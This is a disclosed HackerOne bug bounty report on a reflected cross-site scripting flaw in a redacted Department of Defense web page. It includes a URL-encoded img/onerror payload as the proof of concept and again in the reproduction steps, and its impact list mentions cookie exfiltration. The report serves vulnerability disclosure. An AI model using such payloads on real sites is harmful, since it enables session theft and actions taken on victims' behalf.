---
title: "Reflected XSS at https://█████████ via '███' parameter"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1457277"
url: https://hackerone.com/reports/1457277
severity: medium
state: closed
published: 2022-02-14
submitted: 2022-01-21
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS at https://█████████ via "███" parameter

## Report Details
- **Report ID**: 1457277
- **URL**: https://hackerone.com/reports/1457277
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2022-01-21T12:16:34.245Z
- **Disclosed**: 2022-02-14T21:22:15.328Z

## Reporter
- **Username**: pelegn
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
**Description:**

There is Reflected Cross site scripting issue at the following url:

https://█████████

## Proof Of Concept

https://███████?████████=%22%3E%3Cimg%20src=x%20onerror=alert(document.domain)%3E

█████

Best Regards

@pelegn

## Impact

Cookies Exfiltration
SOAP Bypass
CORS Bypass
Executing javascript on the victim behalf

## System Host(s)
████████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
Navigate to https://█████?████████=%22%3E%3Cimg%20src=x%20onerror=alert(document.domain)%3E

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
